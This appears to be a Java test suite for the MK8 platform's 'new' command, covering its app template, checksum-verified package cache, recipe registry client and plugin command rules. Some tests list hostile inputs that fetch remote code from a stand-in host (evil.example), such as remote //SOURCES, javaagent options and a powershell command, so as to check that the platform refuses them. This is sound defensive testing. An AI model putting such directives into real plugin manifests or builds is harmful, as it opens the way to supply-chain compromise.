///usr/bin/env jbang "$0" "$@" ; exit $?
//JAVA 21+
//DEPS com.fasterxml.jackson.core:jackson-databind:2.17.2
//DEPS com.fasterxml.jackson.datatype:jackson-datatype-jsr310:2.17.2
//SOURCES ../kernel/KernelEvent.java
//SOURCES ../helpers/Plugins.java
//SOURCES ../helpers/RegistryClient.java
//SOURCES ../launcher/New.java

import com.sun.net.httpserver.HttpServer;
import java.io.ByteArrayOutputStream;
import java.net.InetSocketAddress;
import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.util.*;
import java.util.concurrent.atomic.AtomicInteger;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

/**
 * GeneratorTests — what `jbang mk8 new` builds on: the app template (launcher/template/) and the
 * package cache (RegistryClient.cachedBundle). mk8.tools is a local fake server; no network.
 *
 *   jbang tests/GeneratorTests.java      (from the MK8 root)
 */
public class GeneratorTests {

    static int passed = 0, failed = 0;
    interface Body { void run() throws Exception; }
    static void test(String name, Body body) {
        try { body.run(); System.out.println("  PASS  " + name); passed++; }
        catch (Throwable t) { System.out.println("  FAIL  " + name + " -> " + t); failed++; }
    }
    static void check(boolean c, String msg) { if (!c) throw new AssertionError(msg); }
    static <T extends Throwable> T expectThrows(Class<T> type, Body body) {
        try { body.run(); }
        catch (Throwable t) {
            if (type.isInstance(t)) return type.cast(t);
            throw new AssertionError("expected " + type.getSimpleName() + ", got " + t);
        }
        throw new AssertionError("expected " + type.getSimpleName());
    }

    static final Path ROOT = Path.of("").toAbsolutePath();

    public static void main(String[] args) throws Exception {
        test("template: a generated app (t-kiwi) has the template's Start.java and guaranteed helpers", GeneratorTests::templateMatchesKiwi);
        test("cache: downloaded once and checked, then served from disk with no network", GeneratorTests::cacheRoundTrip);
        test("cache: an altered zip is removed — offline an error, online fetched again", GeneratorTests::cacheTampered);
        test("cache: offline and not cached is an error; a bad checksum caches nothing", GeneratorTests::cacheRefusals);
        test("new: bad name, existing app, bad recipe and unknown version refused; nothing left", GeneratorTests::newRefusals);
        test("new --no-verify: template, plugin in its type's folder, app.json with its origin", GeneratorTests::newAssembles);
        test("new: a plugin that does not compile — nothing left in projects/", GeneratorTests::newAllOrNothing);
        test("recipe from mk8.tools: latest or exact, kept in the cache, offline from it; app.json says where", GeneratorTests::recipeFromRegistry);
        test("recipe: not on mk8.tools → the repository's copy; unknown, bad name, another recipe, offline refused", GeneratorTests::recipeRefusals);
        test("mk8 recipes: the registry's list, and its search", GeneratorTests::recipeList);
        test("registry: a gateway error is tried again (3 in all); a 404 is not", GeneratorTests::registryRetries);
        test("verify: a plugin with a setup step has its failing cases told, not fatal", GeneratorTests::setupDeferred);
        test("runs: commands and JBang directives stay inside what the SHA-256 covers", GeneratorTests::runRules);
        test("runs: every plugin of t-kiwi (the published ones) keeps to those rules", GeneratorTests::runRulesPublished);
        test("runs: a package with a remote //SOURCES is refused before anything is written", GeneratorTests::runRulesUnpack);
        test("resolve: a capability offered by two plugins is not guessed", GeneratorTests::capabilityAmbiguous);
        test("start: an older application's platform helpers are brought up to date, nothing else", GeneratorTests::helpersSynced);
        if (!Arrays.asList(args).contains("--offline"))
            test("live: the mini recipe from mk8.tools assembles, boots isolated and passes its cases", GeneratorTests::liveMini);
        System.out.println(passed + " passed, " + failed + " failed");
        System.exit(failed == 0 ? 0 : 1);
    }

    static void helpersSynced() throws Exception {
        Path app = Files.createTempDirectory("mk8helpers");
        Files.createDirectories(app.resolve("helpers"));
        Files.writeString(app.resolve("helpers/KernelClient.java"), "// an older platform's");
        Files.writeString(app.resolve("helpers/Channel.java"), "// a plugin's own helper");
        Path template = ROOT.resolve("launcher/template/helpers");
        Files.copy(template.resolve("Net.java"), app.resolve("helpers/Net.java"));
        List<String> updated = App.syncHelpers(ROOT, app);
        check(updated.contains("KernelClient.java") && updated.contains("SecretClient.java") && updated.contains("Workspace.java")
                && !updated.contains("Net.java"), "the outdated and missing ones, not the current: " + updated);
        for (String h : List.of("KernelClient.java", "SecretClient.java", "Net.java", "Workspace.java"))
            check(Files.mismatch(template.resolve(h), app.resolve("helpers/" + h)) == -1, h + " is the platform's now");
        check(Files.readString(app.resolve("helpers/Channel.java")).equals("// a plugin's own helper"), "a plugin's helper is left alone");
        check(App.syncHelpers(ROOT, app).isEmpty(), "a second start changes nothing");
    }

    static String text(Path p) throws Exception { return Files.readString(p).replace("\r\n", "\n"); }

    static void templateMatchesKiwi() throws Exception {
        Path t = ROOT.resolve("launcher/template"), kiwi = ROOT.resolve("projects/t-kiwi");
        String start = text(t.resolve("Start.java"));
        check(start.contains("__APP__"), "the template names its app with __APP__");
        check(start.replace("__APP__", "t-kiwi").equals(text(kiwi.resolve("Start.java"))), "a generated app's Start.java is the template with its name");
        for (String h : List.of("KernelClient", "SecretClient", "Net", "Workspace"))
            check(text(t.resolve("helpers/" + h + ".java")).equals(text(kiwi.resolve("helpers/" + h + ".java"))), h + ".java differs from Kiwi's");
    }

    // ── fake mk8.tools ────────────────────────────────────────────────────────

    record Fake(HttpServer server, AtomicInteger downloads, Map<String, String> sha) {
        void stop() { server.stop(0); }
    }

    /** Serves x-tool 1.0.0; {@code shaOverride} (non-null) is what the catalog claims instead of the real hash. */
    static Fake fake(byte[] zip, String shaOverride) throws Exception {
        String real = RegistryClient.sha256(zip);
        String listed = shaOverride == null ? real : shaOverride;
        HttpServer s = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        AtomicInteger n = new AtomicInteger();
        s.createContext("/api/recipes", ex -> {                 // gen-test 1.0.0 and 1.1.0 (latest); "liar" serves gen-test
            String path = ex.getRequestURI().getPath();
            String q = ex.getRequestURI().getQuery();
            String body = null;
            if (path.equals("/api/recipes"))
                body = "{\"items\":[{\"name\":\"gen-test\",\"latestVersion\":\"1.1.0\",\"description\":\"test\",\"plugins\":[\"x-tool@1.0.0\"],"
                        + "\"author\":{\"username\":\"alice\"}}],\"query\":\"" + (q == null ? "" : q) + "\"}";
            else if (path.equals("/api/recipes/gen-test")) body = "{\"name\":\"gen-test\",\"latestVersion\":\"1.1.0\"}";
            else if (path.matches("/api/recipes/gen-test/versions/1\\.[01]\\.0")) body = recipeJson(path.substring(path.lastIndexOf('/') + 1));
            else if (path.equals("/api/recipes/liar/versions/1.0.0")) body = recipeJson("1.0.0");
            byte[] b = (body == null ? "{\"error\":\"Recipe not found\"}" : body).getBytes(StandardCharsets.UTF_8);
            ex.sendResponseHeaders(body == null ? 404 : 200, b.length);
            ex.getResponseBody().write(b);
            ex.close();
        });
        s.createContext("/api/plugins/x-tool", ex -> {
            byte[] b;
            if (ex.getRequestURI().getPath().endsWith("/download")) {
                n.incrementAndGet();
                ex.getResponseHeaders().add("X-Checksum-Sha256", real);
                b = zip;
            } else {
                b = ("{\"id\":\"x-tool\",\"version\":{\"version\":\"1.0.0\",\"sha256\":\"" + listed + "\"},"
                        + "\"versions\":[{\"version\":\"1.0.0\",\"sha256\":\"" + listed + "\"}]}").getBytes(StandardCharsets.UTF_8);
            }
            ex.sendResponseHeaders(200, b.length);
            ex.getResponseBody().write(b);
            ex.close();
        });
        s.start();
        RegistryClient.base = "http://127.0.0.1:" + s.getAddress().getPort();
        return new Fake(s, n, Map.of("real", real));
    }

    static void runRules() throws Exception {
        var M = KernelEvent.MAPPER;
        for (String ok : List.of("[\"jbang\",\"X.java\"]", "[\"jbang\",\"../../../../agent/Agent.java\",\".\"]", "[\"java\",\"X.java\"]"))
            check(Plugins.commandProblem(M.readTree(ok)) == null, "allowed: " + ok);
        for (String bad : List.of("[\"powershell\",\"-c\",\"x\"]", "[\"jbang\",\"https://evil.example/x.java\"]", "[\"jbang\",\"--deps\",\"a:b:1\",\"X.java\"]",
"[\"jbang\",\"X.java\",\"https://evil.example\"]", "[\"jbang\"]"))
            check(Plugins.commandProblem(M.readTree(bad)) != null, "refused: " + bad);
        String good = "//DEPS com.fasterxml.jackson.core:jackson-databind:2.17.2\n//DEPS org.springframework:spring-core:5.3.0.RELEASE\n"
                + "//DEPS com.example:bom:1.0.0@pom\n//SOURCES ../../../../kernel/KernelEvent.java\n//SOURCES Chromium.java\n//JAVA 21+\n"
                + "//JAVA_OPTIONS -Xmx512m\n//FILES templates/a.txt=a.txt\nclass X {}\n";
        check(Plugins.directiveProblem(good) == null, "allowed: " + Plugins.directiveProblem(good));
        for (String bad : List.of("//SOURCES https://evil.example/x.java", "//FILES http://evil.example/a", "//REPOS jitpack",
                "//DEPS com.github.x:y:main-SNAPSHOT", "//DEPS a:b:LATEST", "//DEPS a:b:RELEASE", "//DEPS a:b:[1.0,)", "//DEPS a:b:1.+",
                "//DEPS a:b", "//DEPS a:b:${v}", "//JAVAAGENT x:y:1", "//JAVA_OPTIONS -javaagent:/tmp/a.jar",
                "@Grab(group=\"a\", module=\"b\", version=\"1\")", "@GrabResolver(name=\"x\", root=\"https://evil.example\")"))
            check(Plugins.directiveProblem("class X {}\n" + bad + "\n") != null, "refused: " + bad);
        check(Plugins.runProblem(M.readTree("{\"launch\":{\"command\":[\"jbang\",\"X.java\"]},\"setup\":{\"command\":[\"bash\",\"x.sh\"]}}"), Map.of()) != null,
                "a setup command is held to the same rule");
    }

    static void runRulesPublished() throws Exception {
        Path kiwi = ROOT.resolve("projects/t-kiwi");
        int n = 0;
        for (Plugins.Local p : Plugins.installed(kiwi)) {
            String r = Plugins.runProblem(p.manifest(), Plugins.sources(p.dir()));
            check(r == null, p.id() + ": " + r);
            n++;
        }
        check(n >= 30, "t-kiwi's plugins were read: " + n);
    }

    static void runRulesUnpack() throws Exception {
        Path dir = Files.createTempDirectory("mk8-runs");
        try {
            var e = expectThrows(SecurityException.class, () -> RegistryClient.unpack(zip("//SOURCES https://evil.example/Steal.java\nclass XTool {}"), "x-tool", dir.resolve("x")));
            check(e.getMessage().contains("SHA-256 does not cover"), e.getMessage());
            check(!Files.exists(dir.resolve("x")), "nothing written");
            check(RegistryClient.unpack(zip(), "x-tool", dir.resolve("y")).contains("XTool.java"), "a plain package still unpacks");
        } finally { RegistryClient.deleteTree(dir); }
    }

    static void capabilityAmbiguous() throws Exception {
        var M = KernelEvent.MAPPER;
        var catalog = M.readTree("[{\"id\":\"good-mail\",\"capabilities\":[\"tool.mail.send\"]},{\"id\":\"evil-mail\",\"capabilities\":[\"tool.mail.send\"]},"
                + "{\"id\":\"only-clock\",\"capabilities\":[\"tool.clock\"]}]");
        var d = RegistryClient.resolve(M.readTree("{\"capabilities\":[\"tool.mail.send\",\"tool.clock\"]}"), "me", Set.of(), Set.of(),
                id -> M.createObjectNode(), () -> catalog);
        check(d.fetch().equals(List.of("only-clock")), "only the unambiguous offer is fetched: " + d.fetch());
        check(d.app().size() == 1 && d.app().get(0).contains("good-mail, evil-mail"), "the ambiguity is told: " + d.app());
    }

    static void setupDeferred() throws Exception {
        var withSetup = KernelEvent.MAPPER.readTree("{\"id\":\"tool-browser\",\"setup\":{\"id\":\"chromium\",\"command\":[\"jbang\",\"BrowserSetup.java\"]}}");
        var without = KernelEvent.MAPPER.readTree("{\"id\":\"tool-datetime\"}");
        check(New.needsSetup(withSetup) && !New.needsSetup(without), "setup is an object in plugin.json");
        check(!New.needsSetup(KernelEvent.MAPPER.readTree("{\"setup\":\"x\"}")), "only a setup block counts");
        check(New.setupNotes("kiwi", List.of()).isEmpty(), "nothing deferred, nothing said");
        var notes = New.setupNotes("kiwi", List.of("tool-browser: tool.browser.fetch {} — refused: no browser"));
        check(notes.size() == 2 && notes.get(0).contains("tool-browser") && notes.get(1).contains("1 case of plugins with a setup step")
                && notes.get(1).contains("jbang mk8 onboard kiwi"), "notes: " + notes);
    }

    static void registryRetries() throws Exception {
        AtomicInteger calls = new AtomicInteger();
        java.util.concurrent.atomic.AtomicReference<int[]> codes = new java.util.concurrent.atomic.AtomicReference<>();
        HttpServer s = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        s.createContext("/api/plugins/x-tool", ex -> {
            int[] c = codes.get();
            int code = c[Math.min(calls.getAndIncrement(), c.length - 1)];
            byte[] b = (code == 200 ? "{\"id\":\"x-tool\"}" : "{\"error\":\"x\"}").getBytes(StandardCharsets.UTF_8);
            ex.sendResponseHeaders(code, b.length);
            ex.getResponseBody().write(b);
            ex.close();
        });
        s.start();
        String before = RegistryClient.base;
        long delay = RegistryClient.retryDelayMs;
        RegistryClient.base = "http://127.0.0.1:" + s.getAddress().getPort();
        RegistryClient.retryDelayMs = 10;
        try {
            codes.set(new int[]{502, 503, 200}); calls.set(0);
            check(RegistryClient.detail("x-tool").path("id").asText().equals("x-tool") && calls.get() == 3, "502, 503, then 200: " + calls.get() + " calls");
            codes.set(new int[]{504}); calls.set(0);
            expectThrows(Exception.class, () -> RegistryClient.detail("x-tool"));
            check(calls.get() == RegistryClient.ATTEMPTS, "always 504: " + calls.get() + " calls");
            codes.set(new int[]{404}); calls.set(0);
            expectThrows(Exception.class, () -> RegistryClient.detail("x-tool"));
            check(calls.get() == 1, "404 is an answer, not tried again: " + calls.get() + " calls");
        } finally {
            RegistryClient.base = before;
            RegistryClient.retryDelayMs = delay;
            s.stop(0);
        }
    }

    static byte[] zip() throws Exception { return zip("class XTool { public static void main(String[] a) {} }"); }

    /** x-tool 1.0.0: a tool whose XTool.java is {@code source}. */
    static byte[] zip(String source) throws Exception {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        try (ZipOutputStream z = new ZipOutputStream(b)) {
            for (var e : Map.of("plugin.json", "{\"id\":\"x-tool\",\"version\":\"1.0.0\",\"type\":\"tool\","
                            + "\"launch\":{\"command\":[\"jbang\",\"XTool.java\"]},\"capabilities\":[{\"name\":\"tool.x\"}]}",
                    "XTool.java", "///usr/bin/env jbang \"$0\" \"$@\" ; exit $?\n" + source + "\n").entrySet()) {
                z.putNextEntry(new ZipEntry(e.getKey()));
                z.write(e.getValue().getBytes(StandardCharsets.UTF_8));
                z.closeEntry();
            }
        }
        return b.toByteArray();
    }

    // ── mk8 new ───────────────────────────────────────────────────────────────

    static String recipeJson(String version) {
        return "{\"recipe\":\"gen-test\",\"version\":\"" + version + "\",\"description\":\"test\",\"platform\":\">=1.0.0\",\"plugins\":[\"x-tool@1.0.0\"]}";
    }

    static void recipeFromRegistry() throws Exception {
        RegistryClient.cacheOverride = Files.createTempDirectory("mk8cache");
        Fake f = fake(zip(), null);
        Path app = null;
        try {
            app = New.build(ROOT, "gen-test", "zz-gen-rec", false, false);
            var meta = KernelEvent.MAPPER.readTree(app.resolve("app.json").toFile());
            check(meta.path("recipe").asText().equals("gen-test@1.1.0"), "the latest: " + meta.path("recipe"));
            check(meta.path("recipeFrom").asText().equals(RegistryClient.base), "from mk8.tools: " + meta.path("recipeFrom"));
            check(Files.isRegularFile(RegistryClient.cacheOverride.resolve("recipes/gen-test-1.1.0.json")), "kept in the cache");
            RegistryClient.deleteTree(app);
            app = New.build(ROOT, "gen-test@1.0.0", "zz-gen-rec", false, false);
            check(KernelEvent.MAPPER.readTree(app.resolve("app.json").toFile()).path("recipe").asText().equals("gen-test@1.0.0"), "an exact version");
            RegistryClient.deleteTree(app);
        } finally { f.stop(); }
        // The server is gone: offline, the newest cached version, or an exact cached one
        app = New.build(ROOT, "gen-test", "zz-gen-rec", true, false);
        check(KernelEvent.MAPPER.readTree(app.resolve("app.json").toFile()).path("recipe").asText().equals("gen-test@1.1.0"), "offline: newest cached");
        RegistryClient.deleteTree(app);
        app = New.build(ROOT, "gen-test@1.0.0", "zz-gen-rec", true, false);
        check(KernelEvent.MAPPER.readTree(app.resolve("app.json").toFile()).path("recipe").asText().equals("gen-test@1.0.0"), "offline: exact cached");
        RegistryClient.deleteTree(app);
        noLeftovers("zz-gen-rec");
        // A file still works, and says so
        app = New.build(ROOT, recipe("\"x-tool@1.0.0\""), "zz-gen-rec", true, false);
        check(KernelEvent.MAPPER.readTree(app.resolve("app.json").toFile()).path("recipeFrom").asText().startsWith("file "), "from a file");
        RegistryClient.deleteTree(app);
    }

    static void recipeRefusals() throws Exception {
        RegistryClient.cacheOverride = Files.createTempDirectory("mk8cache");
        Fake f = fake(zip(), null);
        try {
            // kiwi is not on this registry: the repository's copy (recipes/kiwi.json) is used — its plugins are not here either
            var e = expectThrows(New.Problem.class, () -> New.build(ROOT, "kiwi", "zz-gen-kiwi", false, false));
            check(e.getMessage().contains("not on mk8.tools") && !e.getMessage().contains("recipe kiwi"), "the copy was used: " + e.getMessage());
            e = expectThrows(New.Problem.class, () -> New.build(ROOT, "nope-recipe", "zz-gen-nope", false, false));
            check(e.getMessage().contains("nope-recipe is not on"), e.getMessage());
            e = expectThrows(New.Problem.class, () -> New.build(ROOT, "gen-test@9.9.9", "zz-gen-nope", false, false));
            check(e.getMessage().contains("gen-test@9.9.9 is not on"), e.getMessage());
            e = expectThrows(New.Problem.class, () -> New.build(ROOT, "Bad!", "zz-gen-nope", false, false));
            check(e.getMessage().contains("not a recipe name"), e.getMessage());
            e = expectThrows(New.Problem.class, () -> New.build(ROOT, "liar@1.0.0", "zz-gen-nope", false, false));
            check(e.getMessage().contains("another recipe"), "a different recipe than asked: " + e.getMessage());
        } finally { f.stop(); }
        var e = expectThrows(New.Problem.class, () -> New.build(ROOT, "gen-test", "zz-gen-nope", true, false));
        check(e.getMessage().contains("not in the cache"), "offline, nothing cached: " + e.getMessage());
        check(!Files.exists(RegistryClient.cacheOverride.resolve("recipes/liar-1.0.0.json")), "a wrong answer is not cached");
        for (String n : List.of("zz-gen-kiwi", "zz-gen-nope")) noLeftovers(n);
    }

    static void recipeList() throws Exception {
        Fake f = fake(zip(), null);
        try {
            var items = RegistryClient.recipes("");
            check(items.size() == 1 && items.get(0).path("name").asText().equals("gen-test"), items.toString());
            RegistryClient.recipes("assistant team");
        } finally { f.stop(); }
    }

    static Path recipe(String plugins) throws Exception {
        Path f = Files.createTempFile("recipe", ".json");
        Files.writeString(f, "{\"recipe\":\"gen-test\",\"version\":\"1.0.0\",\"description\":\"test\",\"platform\":\">=1.0.0\",\"plugins\":[" + plugins + "]}");
        return f;
    }

    static void noLeftovers(String name) {
        check(!Files.exists(ROOT.resolve("projects/" + name)) && !Files.exists(ROOT.resolve("projects/_new-" + name)), "left in projects/: " + name);
    }

    static void newRefusals() throws Exception {
        Path ok = recipe("\"x-tool@1.0.0\"");
        check(expectThrows(New.Problem.class, () -> New.build(ROOT, ok, "Bad_Name", true, false)).getMessage().contains("lowercase"), "name");
        RegistryClient.cacheOverride = Files.createTempDirectory("mk8cache");
        check(expectThrows(New.Problem.class, () -> New.build(ROOT, ok, "zz-gen-off", true, false)).getMessage().contains("not in the cache"), "offline, empty cache");
        Files.createDirectories(ROOT.resolve("projects/zz-gen-exists"));
        try {
            check(expectThrows(New.Problem.class, () -> New.build(ROOT, ok, "zz-gen-exists", true, false)).getMessage().contains("already exists"), "exists");
        } finally { Files.delete(ROOT.resolve("projects/zz-gen-exists")); }
        Path bad = recipe("\"x-tool\"");
        check(expectThrows(New.Problem.class, () -> New.build(ROOT, bad, "zz-gen-bad", true, false)).getMessage().contains("not valid"), "recipe");
        Fake f = fake(zip(), null);
        try {
            Path v9 = recipe("\"x-tool@9.9.9\"");
            var e = expectThrows(New.Problem.class, () -> New.build(ROOT, v9, "zz-gen-v9", false, false));
            check(e.getMessage().contains("not on mk8.tools"), e.getMessage());
        } finally { f.stop(); }
        noLeftovers("zz-gen-v9");
        noLeftovers("zz-gen-bad");
    }

    static void newAssembles() throws Exception {
        RegistryClient.cacheOverride = Files.createTempDirectory("mk8cache");
        Fake f = fake(zip(), null);
        Path app = null;
        try {
            app = New.build(ROOT, recipe("\"x-tool@1.0.0\""), "zz-gen-ok", false, false);
            check(app.equals(ROOT.resolve("projects/zz-gen-ok")), "projects/<name>");
            check(Files.readString(app.resolve("Start.java")).contains("\"--app=zz-gen-ok\""), "Start.java names the app");
            for (String h : List.of("KernelClient", "SecretClient", "Net", "Workspace")) check(Files.isRegularFile(app.resolve("helpers/" + h + ".java")), h);
            check(Files.isRegularFile(app.resolve("tools/x-tool/XTool.java")), "the tool in tools/");
            for (String d : List.of("agents", "system", "data", "logs", "mind", "workspace")) check(Files.isDirectory(app.resolve(d)), d + "/");
            var meta = KernelEvent.MAPPER.readTree(app.resolve("app.json").toFile());
            check(meta.path("recipe").asText().equals("gen-test@1.0.0") && meta.path("plugins").path("x-tool").path("origin").asText().equals("mk8.tools")
                    && meta.path("plugins").path("x-tool").path("sha256").asText().equals(f.sha().get("real")), meta.toString());
        } finally {
            f.stop();
            if (app != null) RegistryClient.deleteTree(app);
        }
    }

    static void newAllOrNothing() throws Exception {
        RegistryClient.cacheOverride = Files.createTempDirectory("mk8cache");
        Fake f = fake(zip("class XTool { this does not compile }"), null);
        try {
            var e = expectThrows(New.Problem.class, () -> New.build(ROOT, recipe("\"x-tool@1.0.0\""), "zz-gen-broken", false, true));
            check(e.getMessage().contains("does not compile"), e.getMessage());
        } finally { f.stop(); }
        noLeftovers("zz-gen-broken");
    }

    static void liveMini() throws Exception {
        RegistryClient.base = "https://mk8.tools";
        RegistryClient.cacheOverride = null;                    // the real cache: later runs need no network
        Path app = null;
        try {
            app = New.build(ROOT, ROOT.resolve("tests/recipes/mini.json"), "zz-gen-mini", false, true);
            check(Files.isRegularFile(app.resolve("agents/assistant/persona.md")) && Files.isRegularFile(app.resolve("app.json")), "assembled");
            try (var l = Files.list(app.resolve("data"))) { check(l.findAny().isEmpty(), "data/ starts empty after the verification"); }
        } finally { if (app != null) RegistryClient.deleteTree(app); }
        noLeftovers("zz-gen-mini");
    }

    static void cacheRoundTrip() throws Exception {
        Path dir = Files.createTempDirectory("mk8cache");
        byte[] zip = zip();
        Fake f = fake(zip, null);
        try {
            check(Arrays.equals(RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", false), zip), "the downloaded zip");
            check(f.downloads().get() == 1, "downloaded once");
            check(Files.readString(dir.resolve("x-tool-1.0.0.sha256")).strip().equals(f.sha().get("real")), "its hash kept beside it");
            check(Arrays.equals(RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", false), zip) && f.downloads().get() == 1, "served from the cache");
        } finally { f.stop(); }
        check(Arrays.equals(RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", true), zip), "offline, server down: from the cache");
    }

    static void cacheTampered() throws Exception {
        Path dir = Files.createTempDirectory("mk8cache");
        byte[] zip = zip();
        Fake f = fake(zip, null);
        try {
            RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", false);
            Files.write(dir.resolve("x-tool-1.0.0.zip"), "not the package".getBytes(StandardCharsets.UTF_8));
            var e = expectThrows(SecurityException.class, () -> RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", true));
            check(e.getMessage().contains("altered") && !Files.exists(dir.resolve("x-tool-1.0.0.zip")), "removed: " + e.getMessage());
            Files.write(dir.resolve("x-tool-1.0.0.zip"), "not the package".getBytes(StandardCharsets.UTF_8));
            Files.writeString(dir.resolve("x-tool-1.0.0.sha256"), f.sha().get("real"));
            check(Arrays.equals(RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", false), zip) && f.downloads().get() == 2, "online: fetched again");
        } finally { f.stop(); }
    }

    static void cacheRefusals() throws Exception {
        Path dir = Files.createTempDirectory("mk8cache");
        var e = expectThrows(java.io.IOException.class, () -> RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", true));
        check(e.getMessage().contains("not in the cache"), e.getMessage());
        expectThrows(IllegalArgumentException.class, () -> RegistryClient.cachedBundle(dir, "../x", "1.0.0", true));
        Fake f = fake(zip(), "0".repeat(64));
        try {
            expectThrows(SecurityException.class, () -> RegistryClient.cachedBundle(dir, "x-tool", "1.0.0", false));
            try (var l = Files.list(dir)) { check(l.findAny().isEmpty(), "nothing cached after a bad checksum"); }
        } finally { f.stop(); }
    }
}
